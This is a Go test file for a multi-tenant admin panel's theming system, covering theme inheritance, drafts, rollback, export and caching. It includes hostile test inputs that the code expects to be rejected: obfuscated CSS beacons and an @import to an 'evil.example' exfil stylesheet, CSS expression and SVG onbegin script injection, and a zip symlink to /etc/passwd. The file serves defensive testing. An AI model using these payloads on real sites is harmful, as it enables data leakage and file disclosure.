package admin_test

import (
	"archive/zip"
	"bytes"
	"context"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"testing"
	"testing/fstest"

	"github.com/ericsonweah/rawgo/primitives/admin"
)

func TestV16DualPersonaCascadeChildThemeSnapshotsWhiteLabelAndExport(t *testing.T) {
	ctx := context.Background()
	dataDir := t.TempDir()

	alphaAdmin := &admin.Principal{
		ID:           "usr_alpha",
		Name:         "Alpha Director",
		TenantID:     "tenant-alpha",
		Roles:        []string{"administrator"},
		IsSuperAdmin: true,
	}
	betaAdmin := &admin.Principal{
		ID:           "usr_beta",
		Name:         "Beta Editor",
		TenantID:     "tenant-beta",
		Roles:        []string{"administrator"},
		IsSuperAdmin: true,
	}

	panel, err := admin.New(admin.Config{
		BrandTitle: "Agency Studio",
		SiteURL:    "https://studio.example",
		DataDir:    dataDir,
		CSRFSecret: []byte("v16-dual-persona-theming-secret-2026"),
		WhiteLabel: admin.AdminWhiteLabelConfig{
			BrandTitle:        "Sovereign Agency",
			LogoMonogram:      "SA",
			HideRawGoBranding: true,
			DefaultThemeMode:  "dark",
			PrimaryColor:      "#0f766e",
		},
		AppThemeOverrides: admin.ThemeAppOverrides{
			RadiusMd:      "0.75rem",
			AdditionalCSS: ".app-layer-banner { border-radius: var(--raw-radius-md); }",
		},
		Authenticator: admin.AuthenticatorFunc(func(r *http.Request) (*admin.Principal, error) {
			if r.Header.Get("X-Tenant") == "beta" {
				return betaAdmin, nil
			}
			return alphaAdmin, nil
		}),
	})
	if err != nil {
		t.Fatalf("admin.New: %v", err)
	}

	// 1. Mount Parent & Child Developer Themes via fs.FS (Layers 2 & 3)
	parentFS := fstest.MapFS{
		"theme.json": &fstest.MapFile{Data: []byte(`{
  "version": 3,
  "$rawgo": {
    "schema": "rawgo-theme.v1",
    "id": "press-parent",
    "title": "Press Parent",
    "tokens": {
      "shared": { "--raw-container-md": "740px" },
      "light":  { "--raw-primary": "#1d4ed8", "--raw-bg": "#ffffff", "--raw-text": "#0f172a" },
      "dark":   { "--raw-primary": "#60a5fa", "--raw-bg": "#0b0f19", "--raw-text": "#f8fafc" }
    }
  }
}`)},
		"style.css":         &fstest.MapFile{Data: []byte("/* Theme Name: Press Parent */\n.parent-masthead { padding-block: 1rem; }\n")},
		"parts/header.html": &fstest.MapFile{Data: []byte(`<header class="custom-part-hdr"><a href="{{home_url}}">{{site_title}}</a>{{nav_primary}}</header>`)},
		"parts/footer.html": &fstest.MapFile{Data: []byte(`<footer class="custom-part-ftr">{{footer_widgets}}<span>{{footer_credit}}</span></footer>`)},
	}
	if _, err := panel.MountThemeFS("press-parent", parentFS); err != nil {
		t.Fatalf("MountThemeFS parent: %v", err)
	}

	childFS := fstest.MapFS{
		"style.css": &fstest.MapFile{Data: []byte("/*\nTheme Name: Agency Child\nTemplate: press-parent\nVersion: 2.1.0\n*/\n.child-accent { font-weight: 700; }\n")},
		"theme.json": &fstest.MapFile{Data: []byte(`{
  "version": 3,
  "$rawgo": {
    "id": "agency-child",
    "parent": "press-parent",
    "tokens": {
      "light": { "--raw-primary": "#0f766e" }
    }
  }
}`)},
		"parts/header.html": &fstest.MapFile{Data: []byte(`<header class="child-part-hdr"><a href="{{home_url}}">{{site_title}}</a>{{nav_primary}}</header>`)},
	}
	if _, err := panel.MountThemeFS("agency-child", childFS); err != nil {
		t.Fatalf("MountThemeFS child: %v", err)
	}

	if _, err := panel.ActivateThemeForTenant(ctx, alphaAdmin, "agency-child"); err != nil {
		t.Fatalf("ActivateThemeForTenant(alpha): %v", err)
	}

	// Verify Tenant Isolation: tenant-beta still uses default-editorial, NOT agency-child!
	if betaActive := panel.ActiveThemeForTenant("tenant-beta").ID; betaActive == "agency-child" {
		t.Fatalf("tenant-alpha activation leaked into tenant-beta (%q)", betaActive)
	}

	// Verify 5-Layer Snapshot Resolution (Base -> Parent -> Child -> AppOverrides)
	snap0 := panel.ResolveTenantThemeSnapshot("tenant-alpha", "", false)
	if snap0.ParentThemeID != "press-parent" || snap0.ResolvedStyles.ContentSize != "740px" || snap0.ResolvedStyles.PrimaryColor != "#0f766e" || snap0.ResolvedStyles.RadiusMd != "0.75rem" {
		t.Fatalf("unexpected 5-layer cascade styles: parent=%q styles=%+v", snap0.ParentThemeID, snap0.ResolvedStyles)
	}
	for _, wantCSS := range []string{
		"@layer reset, tokens, base, themes, layout, components, utilities, overrides;",
		"--raw-primary-light: #0f766e;",
		"light-dark(",
		".parent-masthead",
		".child-accent",
		".app-layer-banner",
	} {
		if !strings.Contains(snap0.CSS, wantCSS) {
			t.Fatalf("compiled snapshot CSS missing %q:\n%s", wantCSS, snap0.CSS)
		}
	}
	if !snap0.ContrastPasses {
		t.Fatalf("expected WCAG AA contrast pass, got %+v", snap0.ContrastChecks)
	}

	// 2. Escape-Aware CSS Injection & Symlink Zip Security Checks
	for _, badCSS := range []string{
		`body { background: u\72l(https://evil.example/beacon.png); }`,
		`body { background: u/*c*/rl(https://evil.example/beacon.png); }`,
		`@\69mport "https://evil.example/exfil.css";`,
		`.x { width: e\78pression(alert(1)); }`,
	} {
		if _, err := panel.SaveCustomizerChangeset(ctx, alphaAdmin, admin.CustomizerChangeset{
			ThemeID:       "agency-child",
			AdditionalCSS: badCSS,
		}, true); err == nil {
			t.Fatalf("expected obfuscated CSS payload to be rejected: %q", badCSS)
		}
	}

	var symZip bytes.Buffer
	zw := zip.NewWriter(&symZip)
	hdr := &zip.FileHeader{Name: "evil-theme/style.css", Method: zip.Deflate}
	hdr.SetMode(os.ModeSymlink | 0o777)
	fw, _ := zw.CreateHeader(hdr)
	_, _ = fw.Write([]byte("/etc/passwd"))
	_ = zw.Close()
	if _, err := panel.InstallUploadedThemeBundle(ctx, alphaAdmin, "evil.zip", symZip.Bytes()); err == nil {
		t.Fatal("expected symlink entry in uploaded theme .zip to be rejected")
	}

	// 3. Draft Preview vs Published + Revisions + Rollback + Deterministic .zip Export
	if _, err := panel.SaveCustomizerChangeset(ctx, alphaAdmin, admin.CustomizerChangeset{
		ThemeID:           "agency-child",
		PrimaryColor:      "#7c3aed",
		DisplayHeaderText: true,
		AdditionalCSS:     ".draft-preview-badge { border-inline-start: 3px solid var(--raw-primary); }",
	}, false); err != nil {
		t.Fatalf("SaveCustomizerChangeset draft: %v", err)
	}
	liveDuringDraft := panel.ResolveTenantThemeSnapshot("tenant-alpha", "agency-child", false)
	draftSnap := panel.ResolveTenantThemeSnapshot("tenant-alpha", "agency-child", true)
	if strings.Contains(liveDuringDraft.CSS, "#7c3aed") || strings.Contains(liveDuringDraft.CSS, ".draft-preview-badge") {
		t.Fatal("draft Customizer colors/CSS leaked into published snapshot")
	}
	if !strings.Contains(draftSnap.CSS, "#7c3aed") || !strings.Contains(draftSnap.CSS, ".draft-preview-badge") {
		t.Fatal("draft snapshot missing draft Customizer colors/CSS")
	}

	// Publish v1 (#4338ca), then Publish v2 (#9a3412), then Rollback to v1
	if _, err := panel.SaveCustomizerChangeset(ctx, alphaAdmin, admin.CustomizerChangeset{
		ThemeID:           "agency-child",
		SiteTitle:         "Alpha Sovereign Dispatch",
		PrimaryColor:      "#4338ca",
		DisplayHeaderText: true,
		AdditionalCSS:     ".rev-one-marker { font-weight: 600; }",
	}, true); err != nil {
		t.Fatalf("Publish v1: %v", err)
	}
	revsAfterV1 := panel.ListThemeRevisions("tenant-alpha", "agency-child")
	if len(revsAfterV1) == 0 {
		t.Fatal("expected revision recorded on publish v1")
	}
	rev1ID := revsAfterV1[0].RevisionID

	if _, err := panel.SaveCustomizerChangeset(ctx, alphaAdmin, admin.CustomizerChangeset{
		ThemeID:           "agency-child",
		SiteTitle:         "Alpha Sovereign Dispatch",
		PrimaryColor:      "#9a3412",
		DisplayHeaderText: true,
		AdditionalCSS:     ".rev-two-marker { font-weight: 700; }",
	}, true); err != nil {
		t.Fatalf("Publish v2: %v", err)
	}
	if _, err := panel.RollbackThemeRevision(ctx, alphaAdmin, "agency-child", rev1ID); err != nil {
		t.Fatalf("RollbackThemeRevision: %v", err)
	}
	rolledSnap := panel.ResolveTenantThemeSnapshot("tenant-alpha", "agency-child", false)
	if rolledSnap.ResolvedStyles.PrimaryColor != "#4338ca" || !strings.Contains(rolledSnap.CSS, ".rev-one-marker") || strings.Contains(rolledSnap.CSS, ".rev-two-marker") {
		t.Fatalf("rollback failed: primary=%q css=%s", rolledSnap.ResolvedStyles.PrimaryColor, rolledSnap.CSS)
	}

	// Deterministic .zip Export & HTTP endpoint
	zipA, err := panel.ExportThemeBundleZip("tenant-alpha", "agency-child")
	if err != nil {
		t.Fatalf("ExportThemeBundleZip A: %v", err)
	}
	zipB, err := panel.ExportThemeBundleZip("tenant-alpha", "agency-child")
	if err != nil {
		t.Fatalf("ExportThemeBundleZip B: %v", err)
	}
	if !bytes.Equal(zipA, zipB) {
		t.Fatal("expected ExportThemeBundleZip to be byte-for-byte deterministic")
	}
	zipAPIRec := httptest.NewRecorder()
	panel.ServeHTTP(zipAPIRec, httptest.NewRequest(http.MethodGet, "/admin/api/themes/export.zip?theme=agency-child", nil))
	if zipAPIRec.Code != http.StatusOK || zipAPIRec.Header().Get("Content-Type") != "application/zip" || !bytes.Equal(zipAPIRec.Body.Bytes(), zipA) {
		t.Fatalf("GET /admin/api/themes/export.zip mismatch: code=%d ct=%q", zipAPIRec.Code, zipAPIRec.Header().Get("Content-Type"))
	}

	// 4. Iframe-Isolated Customizer (zero parent CSS bleed) + Same-Origin Preview Frame + White-Labeling
	custRec := httptest.NewRecorder()
	panel.ServeHTTP(custRec, httptest.NewRequest(http.MethodGet, "/admin/customize?theme=agency-child", nil))
	assertStrictCSPAndAccessibleHTML(t, "/admin/customize", custRec)
	custHTML := custRec.Body.String()
	if strings.Contains(custHTML, `<link rel="stylesheet" href="/admin/site-editor/theme.css`) {
		t.Fatal("/admin/customize must NOT inject public theme.css into the Admin parent DOM")
	}
	if !strings.Contains(custHTML, `id="rg-customize-preview-iframe"`) || !strings.Contains(custHTML, `title="Live Site Preview"`) {
		t.Fatal("/admin/customize missing accessible Live Site Preview iframe")
	}
	if !strings.Contains(custHTML, `data-rg-admin-mode="dark"`) || strings.Contains(custHTML, "About RawGo") {
		t.Fatal("expected WhiteLabel dark mode and HideRawGoBranding to apply to Admin shell")
	}

	frameRec := httptest.NewRecorder()
	panel.ServeHTTP(frameRec, httptest.NewRequest(http.MethodGet, "/admin/customize/preview-frame?theme=agency-child&draft=1&color_scheme=dark", nil))
	if frameRec.Code != http.StatusOK || frameRec.Header().Get("X-Frame-Options") != "SAMEORIGIN" || !strings.Contains(frameRec.Header().Get("Content-Security-Policy"), "frame-ancestors 'self'") {
		t.Fatalf("preview-frame headers mismatch: code=%d xfo=%q csp=%q", frameRec.Code, frameRec.Header().Get("X-Frame-Options"), frameRec.Header().Get("Content-Security-Policy"))
	}
	if strings.Contains(frameRec.Body.String(), " style=") || !strings.Contains(frameRec.Body.String(), `<meta name="color-scheme" content="dark">`) {
		t.Fatalf("preview-frame CSP or color-scheme meta mismatch:\n%s", frameRec.Body.String())
	}

	// Verify /admin/white-label screen & /admin/assets/admin-theme.css ETag
	wlRec := httptest.NewRecorder()
	panel.ServeHTTP(wlRec, httptest.NewRequest(http.MethodGet, "/admin/white-label", nil))
	assertStrictCSPAndAccessibleHTML(t, "/admin/white-label", wlRec)

	adminCSSRec := httptest.NewRecorder()
	panel.ServeHTTP(adminCSSRec, httptest.NewRequest(http.MethodGet, "/admin/assets/admin-theme.css", nil))
	if adminCSSRec.Code != http.StatusOK || !strings.Contains(adminCSSRec.Body.String(), "@layer overrides") || !strings.Contains(adminCSSRec.Body.String(), "#0f766e") {
		t.Fatalf("admin-theme.css mismatch: code=%d body=%s", adminCSSRec.Code, adminCSSRec.Body.String())
	}

	// 5. PublicSiteHandler: Custom child header.html + inherited parent footer.html + primary-sidebar widget + ETag 304
	_, _ = panel.AddWidgetInstance(ctx, alphaAdmin, "primary-sidebar", "text", "Agency Sidebar", "Sidebar widget active.", 5, "")
	pub := panel.PublicSiteHandler(admin.PublicSiteOptions{TenantID: "tenant-alpha"})

	pubHome := httptest.NewRecorder()
	pub.ServeHTTP(pubHome, httptest.NewRequest(http.MethodGet, "/", nil))
	homeHTML := pubHome.Body.String()
	for _, want := range []string{
		`class="child-part-hdr"`,  // Child theme header part override
		`class="custom-part-ftr"`, // Inherited parent theme footer part
		`Agency Sidebar`,          // primary-sidebar widget area rendered
		`?theme=agency-child&amp;ver=`,
	} {
		if !strings.Contains(homeHTML, want) {
			t.Fatalf("PublicSiteHandler HTML missing %q:\n%s", want, homeHTML)
		}
	}

	css200 := httptest.NewRecorder()
	pub.ServeHTTP(css200, httptest.NewRequest(http.MethodGet, "/assets/theme.css", nil))
	etag := css200.Header().Get("ETag")
	if css200.Code != http.StatusOK || etag == "" {
		t.Fatalf("expected 200 OK with ETag on /assets/theme.css, got code=%d etag=%q", css200.Code, etag)
	}
	req304 := httptest.NewRequest(http.MethodGet, "/assets/theme.css", nil)
	req304.Header.Set("If-None-Match", etag)
	css304 := httptest.NewRecorder()
	pub.ServeHTTP(css304, req304)
	if css304.Code != http.StatusNotModified {
		t.Fatalf("expected 304 Not Modified on /assets/theme.css, got %d", css304.Code)
	}

	// 6. Verify anonymous draft=1 isolation, static theme assets, XML SVG security, FSE templates & overlay export
	anonPanel, err := admin.New(admin.Config{
		DataDir:              t.TempDir(),
		AllowUnauthenticated: false,
		CSRFSecret:           []byte("anon-draft-check-secret"),
		Authenticator: admin.AuthenticatorFunc(func(r *http.Request) (*admin.Principal, error) {
			if r.Header.Get("X-Admin") == "1" {
				return alphaAdmin, nil
			}
			return nil, nil
		}),
	})
	if err != nil {
		t.Fatalf("anonPanel New: %v", err)
	}
	if _, err := anonPanel.MountThemeFS("studio-font-theme", fstest.MapFS{
		"theme.json": &fstest.MapFile{Data: []byte(`{"version":3,"$rawgo":{"id":"studio-font-theme","tokens":{"light":{"--raw-primary":"oklch(0.45 0.18 260)","--raw-bg":"#ffffff","--raw-text":"#0f172a"}}}}`)},
		"style.css":  &fstest.MapFile{Data: []byte(`@font-face { font-family: "StudioSans"; src: url('./assets/fonts/studio.woff2') format("woff2"); }`)},
		"assets/fonts/studio.woff2": &fstest.MapFile{Data: []byte("wOF2\x00\x01\x00\x00mockfont")},
		"templates/index.html":      &fstest.MapFile{Data: []byte(`<section class="fse-index-shell"><main id="wp--skip-link--target">{{content}}</main></section>`)},
	}); err != nil {
		t.Fatalf("MountThemeFS studio-font-theme: %v", err)
	}
	_, _ = anonPanel.ActivateThemeForTenant(ctx, alphaAdmin, "studio-font-theme")
	_, _ = anonPanel.SaveCustomizerChangeset(ctx, alphaAdmin, admin.CustomizerChangeset{
		ThemeID:       "studio-font-theme",
		AdditionalCSS: ".secret-unpublished-draft { outline: 2px dashed red; }",
	}, false)

	anonPub := anonPanel.PublicSiteHandler(admin.PublicSiteOptions{TenantID: "tenant-alpha"})
	anonDraftRec := httptest.NewRecorder()
	anonPub.ServeHTTP(anonDraftRec, httptest.NewRequest(http.MethodGet, "/assets/theme.css?draft=1", nil))
	if strings.Contains(anonDraftRec.Body.String(), ".secret-unpublished-draft") {
		t.Fatal("anonymous request to /assets/theme.css?draft=1 leaked unpublished draft CSS!")
	}
	pvSig := anonPanel.SignCustomizerPreviewToken("tenant-alpha", "studio-font-theme")
	signedDraftRec := httptest.NewRecorder()
	anonPub.ServeHTTP(signedDraftRec, httptest.NewRequest(http.MethodGet, "/assets/theme.css?draft=1&pv_sig="+pvSig, nil))
	if !strings.Contains(signedDraftRec.Body.String(), ".secret-unpublished-draft") {
		t.Fatal("HMAC-signed preview request should receive draft CSS")
	}

	fontRec := httptest.NewRecorder()
	anonPub.ServeHTTP(fontRec, httptest.NewRequest(http.MethodGet, "/assets/_themes/studio-font-theme/fonts/studio.woff2", nil))
	if fontRec.Code != http.StatusOK || fontRec.Header().Get("Content-Type") != "font/woff2" {
		t.Fatalf("expected 200 OK font/woff2 on static theme asset, got code=%d ct=%q", fontRec.Code, fontRec.Header().Get("Content-Type"))
	}

	fseHomeRec := httptest.NewRecorder()
	anonPub.ServeHTTP(fseHomeRec, httptest.NewRequest(http.MethodGet, "/", nil))
	if !strings.Contains(fseHomeRec.Body.String(), `class="fse-index-shell"`) {
		t.Fatalf("expected PublicSiteHandler to execute FSE templates/index.html, got:\n%s", fseHomeRec.Body.String())
	}

	if admin.SanitizeBrandSVG(`<svg xmlns="http://www.w3.org/2000/svg"><animate onbegin="alert(1)"/></svg>`) != "" {
		t.Fatal("expected SanitizeBrandSVG to reject SVG with onbegin event handler")
	}
	if admin.ExecuteThemeTemplateSlots("<div\nstyle=\"color:red\">{{content}}</div>", map[string]string{"content": "hi"}) != "" {
		t.Fatal("expected ExecuteThemeTemplateSlots to reject newline-separated inline style= attribute")
	}

	_, overlayFiles, err := panel.ExportThemeOverlayFiles("tenant-alpha", "agency-child")
	if err != nil || len(overlayFiles["theme.json"]) == 0 || len(overlayFiles["customizer.css"]) == 0 {
		t.Fatalf("expected ExportThemeOverlayFiles to emit theme.json and customizer.css, got err=%v keys=%d", err, len(overlayFiles))
	}

	// 7. Verify Layout-as-Theme Blade file discovery (docblock + <style @themeStyle>) & overlay dir export
	bladeSpec, err := panel.MountThemeFS("MyFirstTheme", fstest.MapFS{
		"layout.blade.html": &fstest.MapFile{Data: []byte("{{--\n@theme\nTitle: My First Blade Theme\nPalette: dark\n--}}\n<!DOCTYPE html><html><head><style @themeStyle>\n@layer components { .blade-hero { padding: 2rem; } }\n</style></head><body>@yield('content')</body></html>")},
	})
	if err != nil {
		t.Fatalf("MountThemeFS MyFirstTheme: %v", err)
	}
	if bladeSpec.ID != "my-first-theme" || bladeSpec.Title != "My First Blade Theme" || bladeSpec.PaletteTone != "dark" {
		t.Fatalf("unexpected Blade theme metadata: %+v", bladeSpec)
	}
	bladeSnap := panel.ResolveTenantThemeSnapshot("tenant-alpha", "my-first-theme", false)
	if !strings.Contains(bladeSnap.CSS, ".blade-hero") {
		t.Fatalf("expected <style @themeStyle> extracted into compiled CSS, got:\n%s", bladeSnap.CSS)
	}
	overlayDir := t.TempDir()
	if err := panel.ExportThemeToDirWithMode("tenant-alpha", "agency-child", overlayDir, "overlay"); err != nil {
		t.Fatalf("ExportThemeToDirWithMode(overlay): %v", err)
	}
	if _, err := os.Stat(overlayDir + "/theme.json"); err != nil {
		t.Fatalf("expected overlay export theme.json: %v", err)
	}
}

func BenchmarkAdminTenantThemeSnapshotAndHTTP304(b *testing.B) {
	panel, err := admin.New(admin.Config{AllowUnauthenticated: true})
	if err != nil {
		b.Fatal(err)
	}
	snap := panel.ResolveTenantThemeSnapshot("tenant-bench", "default-editorial", false)
	pub := panel.PublicSiteHandler(admin.PublicSiteOptions{TenantID: "tenant-bench"})

	b.Run("AtomicSnapshotResolve", func(b *testing.B) {
		b.ReportAllocs()
		b.RunParallel(func(pb *testing.PB) {
			for pb.Next() {
				s := panel.ResolveTenantThemeSnapshot("tenant-bench", "default-editorial", false)
				if s.VersionHash == "" {
					b.Fatal("empty VersionHash")
				}
			}
		})
	})

	b.Run("PublicThemeCSS304", func(b *testing.B) {
		b.ReportAllocs()
		b.RunParallel(func(pb *testing.PB) {
			for pb.Next() {
				req := httptest.NewRequest(http.MethodGet, "/assets/theme.css?ver="+snap.VersionHash, nil)
				req.Header.Set("If-None-Match", snap.ETag)
				rec := httptest.NewRecorder()
				pub.ServeHTTP(rec, req)
				if rec.Code != http.StatusNotModified {
					b.Fatalf("status=%d", rec.Code)
				}
			}
		})
	})
}
